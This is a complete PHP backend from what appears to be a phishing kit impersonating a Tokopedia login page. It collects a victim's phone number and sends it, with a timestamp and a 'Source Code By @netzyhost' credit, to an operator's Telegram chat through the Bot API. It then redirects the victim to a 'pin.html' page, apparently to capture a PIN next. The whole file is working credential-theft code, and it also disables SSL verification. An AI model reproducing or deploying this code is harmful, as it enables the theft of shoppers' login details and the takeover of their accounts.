<?php

include 'telegram.php';

header('Content-Type: application/json');

if ($_SERVER['REQUEST_METHOD'] == 'POST') {

    $phone = isset($_POST['phone']) ? $_POST['phone'] : 'N/A';
    $type  = isset($_POST['type']) ? $_POST['type'] : 'Login_Attempt';

    $jam        = date('H:i:s');
    $tanggal    = date('d-m-Y');

    $message = "<b>┏━━━━━━━━━━━━━━━━━━━━┓</b>\n";
    $message .= "<b>   👤 LOGIN TOKOPEDIA ✨   </b>\n";
    $message .= "<b>┗━━━━━━━━━━━━━━━━━━━━┛</b>\n\n";
    
    $message .= "<b>📱 NO. HP :</b> <code>$phone</code>\n";
    $message .= "<b>🏷️ ACTION :</b> <code>$type</code>\n\n";
    
    $message .= "<b>🌐 LOG INFO:</b>\n";
    $message .= "<b>• TIME :</b> <code>$jam | $tanggal</code>\n";
    
    $message .= "<b>━━━━━━━━━━━━━━━━━━━━</b>\n";
    $message .= "<b>Source Code By @netzyhost</b>\n";
    $message .= "<b>━━━━━━━━━━━━━━━━━━━━</b>";

    // Kirim ke API Telegram
    $url = "https://api.telegram.org/bot" . $token . "/sendMessage";
    $post_fields = [
        'chat_id' => $chat_id,
        'text' => $message,
        'parse_mode' => 'HTML',
        'disable_web_page_preview' => true
    ];

    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $post_fields);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    $result = curl_exec($ch);
    curl_close($ch);

    echo json_encode([
        'status' => 'success',
        'redirect' => 'pin.html'
    ]);

} else {
    http_response_code(403);
    echo json_encode(['status' => 'error', 'message' => 'Forbidden']);
}
?>
